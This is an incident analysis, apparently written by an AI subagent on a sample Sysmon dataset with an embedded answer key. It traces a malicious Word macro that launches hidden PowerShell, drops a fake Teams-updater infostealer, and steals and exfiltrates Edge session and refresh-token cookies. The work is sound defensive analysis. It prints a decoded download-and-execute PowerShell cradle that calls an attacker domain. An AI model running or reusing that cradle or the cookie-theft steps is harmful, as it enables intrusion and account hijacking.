# Endpoint Telemetry Analysis: Session Hijack / Token Theft

**Source:** `sample/sysmon_session_hijack.json` (Microsoft-Windows-Sysmon/Operational)
**Host:** FIN-WS-0427.contoso.com (10.42.17.83)
**User context:** CONTOSO\jordan.miller (Medium integrity throughout — no privilege escalation observed)
**Window:** 2026-05-27 14:32:11Z to 14:33:18Z (~67 seconds, fully automated)
**Analyst:** endpoint-analyst subagent (findings derived from raw fields; embedded `_comment`/`RuleName` used only for validation)

The activity reconstructs cleanly into a single attack chain via ProcessGuid/ParentProcessGuid lineage. This is a browser-cookie/refresh-token theft operation — the endgame is identity (Entra/Azure AD session hijack), not local privilege.

## Process Lineage (derived from GUIDs)

```
explorer.exe (PPID 6312, ...0044)
  └─ WINWORD.EXE (PID 4821, GUID ...0a01)        opens Invoice_Q2_Reconciliation.docm
       └─ powershell.exe (PID 7720, GUID ...0a02)   -nop -w hidden -enc  [downloader]
            └─ MSTeamsUpdate.exe (PID 9044, GUID ...0a03)  [infostealer]
```

The links are confirmed by GUID matching, not by labels: WINWORD `...0a01` is parent of PowerShell `...0a02`; PowerShell `...0a02` is parent of MSTeamsUpdate `...0a03`. An Office app spawning hidden PowerShell is anomalous on its face.

## Timeline (chronological, UTC)

| Time | Event | What the raw data shows |
|---|---|---|
| 14:32:11.345 | Sysmon 1 | WINWORD.EXE opens `C:\Users\jordan.miller\Downloads\Invoice_Q2_Reconciliation.docm` (macro-enabled doc). Parent explorer.exe = user double-click. |
| 14:32:48.882 | Sysmon 1 | WINWORD spawns `powershell.exe -nop -w hidden -enc <b64>`. No-profile + hidden window + encoded = classic macro-launched stager. |
| 14:32:49.014 | Sysmon 22 | PowerShell (PID 7720) DNS query for `cdn-teams-update.com` → resolves `185.220.101.47`. |
| 14:32:50.221 | Sysmon 3 | PowerShell TCP 10.42.17.83:51244 → 185.220.101.47:443 (`cdn-teams-update.com`). Payload pull. |
| 14:33:02.557 | Sysmon 11 | PowerShell writes `C:\Users\jordan.miller\AppData\Roaming\MSTeamsUpdate.exe`. Masquerading as Teams updater in %APPDATA%. |
| 14:33:05.103 | Sysmon 1 | MSTeamsUpdate.exe executes `--silent --profile Default`. OriginalFileName = `stub.exe` (PE name mismatch with on-disk name). |
| 14:33:07.668 | Sysmon 10 | MSTeamsUpdate.exe opens handle to `msedge.exe` (PID 5120) with GrantedAccess `0x1410`. CallTrace ends in `UNKNOWN(0x...)` = unbacked/non-image memory. |
| 14:33:09.214 | Sysmon 11 | Staged copy `~edge_net_cookies.db` written to Temp (source = Edge `Network\Cookies`, contains ESTSAUTH / ESTSAUTHPERSISTENT / x-ms-RefreshTokenCredential). |
| 14:33:09.498 | Sysmon 11 | Staged copy `~edge_localstate.json` written to Temp (source = Edge `Local State` os_crypt key used to AES-GCM decrypt cookies). |
| 14:33:14.337 | Sysmon 11 | `harvest_FIN-WS-0427.zip` archive created in Temp. |
| 14:33:18.902 | Sysmon 3 | MSTeamsUpdate TCP 10.42.17.83:51388 → `91.215.85.39:443` (`api.metrics-collector.net`). Exfil channel (distinct from download C2). |

Note on GrantedAccess `0x1410`: this is PROCESS_VM_READ (0x10) | PROCESS_QUERY_LIMITED_INFORMATION (0x1000) | PROCESS_QUERY_INFORMATION (0x400). Read-only memory access — consistent with credential/cookie scraping, not injection (no PROCESS_VM_WRITE/CREATE_THREAD). The targeting of msedge.exe plus the `Local State` DPAPI key theft strongly implies app-bound-encryption bypass / in-memory cookie extraction rather than simple file copy.

## Decoded PowerShell (cleartext)

The `-enc` blob (decoded UTF-16LE):
```
IEX (New-Object Net.WebClient).DownloadString('https://cdn-teams-update.com/u.ps1')
```
A fileless download-cradle that pulls and executes a remote script in memory.

## IOCs

Network:
- `185.220.101.47` — download/C2 (resolved from cdn-teams-update.com). Note: this is a well-known Tor exit-node range historically.
- `91.215.85.39` — exfil endpoint
- `cdn-teams-update.com` — staging domain (Teams-themed typosquat), hosts `u.ps1`
- `api.metrics-collector.net` — exfil domain (benign-sounding "metrics/telemetry" lure)
- `https://cdn-teams-update.com/u.ps1` — second-stage script URL

Host / files:
- `C:\Users\jordan.miller\Downloads\Invoice_Q2_Reconciliation.docm` — initial lure
- `C:\Users\jordan.miller\AppData\Roaming\MSTeamsUpdate.exe` — infostealer (masquerade; OriginalFileName stub.exe)
- `C:\Users\jordan.miller\AppData\Local\Temp\~edge_net_cookies.db` — staged cookie DB
- `C:\Users\jordan.miller\AppData\Local\Temp\~edge_localstate.json` — staged DPAPI key
- `C:\Users\jordan.miller\AppData\Local\Temp\harvest_FIN-WS-0427.zip` — exfil archive

Hashes (SHA256):
- WINWORD: `2F1A9B0C4D8E7F6A5B4C3D2E1F0A9B8C7D6E5F4A3B2C1D0E9F8A7B6C5D4E3F2A` (likely legit binary path; verify)
- powershell.exe instance: `908C2E5F1B7A4D3C6E9F0A1B2C3D4E5F60718293A4B5C6D7E8F90A1B2C3D4E5F`
- MSTeamsUpdate.exe (stealer): `7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D5C4B3A2918F7E6D`

Identity (high-value targets stolen): ESTSAUTH, ESTSAUTHPERSISTENT, x-ms-RefreshTokenCredential — these are Entra ID / Microsoft 365 session and refresh-token cookies. Theft enables AAD session hijack and MFA bypass downstream.

## ATT&CK Techniques (evidence + confidence)

| Technique | Evidence (raw) | Confidence |
|---|---|---|
| T1566.001 Spearphishing Attachment | .docm opened from Downloads by explorer→WINWORD | Medium-High (delivery vector pre-attachment not in telemetry) |
| T1204.002 User Execution: Malicious File | WINWORD opens macro doc, then spawns child process | High |
| T1059.001 PowerShell | `powershell.exe -nop -w hidden -enc` child of Office | High |
| T1027 Obfuscated/Encoded | base64 UTF-16LE `-enc` payload | High |
| T1071.001 / T1105 Web Protocols + Ingress Tool Transfer | DNS + 443 connection to cdn-teams-update.com, then EXE dropped | High |
| T1036.005 Masquerading: Match Legit Name | "MSTeamsUpdate.exe" in %APPDATA%, PE OriginalFileName=stub.exe | High |
| T1555.003 Credentials from Web Browsers | Process VM_READ of msedge.exe + theft of Local State DPAPI key | High |
| T1539 Steal Web Session Cookie | staged copy of Edge Cookies DB containing ESTSAUTH tokens | High |
| T1560.001 Archive via Utility | harvest_FIN-WS-0427.zip created before exfil | Medium-High (zip seen; archiving tool not directly logged) |
| T1567.002 Exfil to Cloud/Web Service | 443 outbound to api.metrics-collector.net from stealer | Medium-High (connection confirmed; payload contents not captured) |

Independent assessment agrees with the embedded answer-key labels in all cases. One refinement: the Process Access (EventID 10) is labeled injection-adjacent but the GrantedAccess mask (0x1410, read-only) indicates credential harvesting, not code injection — mapped to T1555.003, which matches.

## Out-of-place browser execution
No browser was launched with anomalous flags here — msedge.exe (PID 5120) is the victim of memory access, not an attacker-spawned process. The suspicious `--silent --profile Default` flags belong to MSTeamsUpdate.exe (the stealer masquerading), not a real browser. Worth noting as a detection: non-browser processes reading `msedge.exe` memory or touching the Edge `User Data` / `Local State` paths.

## Questions / Gaps to investigate in other sources

1. **Visibility gap — no Windows Security log:** This dataset is Sysmon-only. There are NO 4624/4625/4672 records, so the interactive logon, logon type, session source IP, and any privilege escalation cannot be confirmed. Pull Security.evtx for FIN-WS-0427 around 14:30-14:35Z.
2. **Identity logs are the critical follow-up:** Stolen ESTSAUTH/refresh tokens enable Entra ID session hijack. Query Azure AD Sign-in logs for jordan.miller after 14:33:18Z for sign-ins from new IPs/ASNs (especially the C2/exfil ranges or unusual geos), impossible-travel, and "token issued without MFA challenge" / SSO with anomalous device. Check Azure AD Audit logs for added MFA methods, app consent grants, or mail-forwarding rules post-compromise.
3. **Second-stage unknown:** `u.ps1` content was never captured (fileless IEX). Retrieve from proxy/web cache or sandbox the URL to learn full capabilities.
4. **Email vector:** The .docm origin (sender, subject, attachment hash) is not in endpoint data — pull from mail gateway / O365 message trace.
5. **Archive vs exfil correlation:** harvest_FIN-WS-0427.zip (14:33:14) and the exfil connection (14:33:18) are temporally adjacent but the bytes uploaded aren't proven to be that zip — confirm with proxy/netflow byte counts to api.metrics-collector.net.
6. **Scope / lateral movement:** Single host in this dataset. No remote service creation, WMI, or PsExec patterns observed here — but check whether MSTeamsUpdate.exe or u.ps1 hash appears on other endpoints, and whether the stolen tokens were used to access shared M365 resources (SharePoint/Exchange) that could pivot to other identities.
7. **Persistence not observed in this window:** No Sysmon EventID 13 (registry Run keys), scheduled task, or service install captured. Given the stealer dropped to %APPDATA%, verify autoruns/Run keys and Scheduled Tasks separately — persistence may exist outside this capture window.

**Confidence in overall chain: High.** The GUID lineage is internally consistent and the file/network artifacts corroborate each stage independently of the descriptive labels.
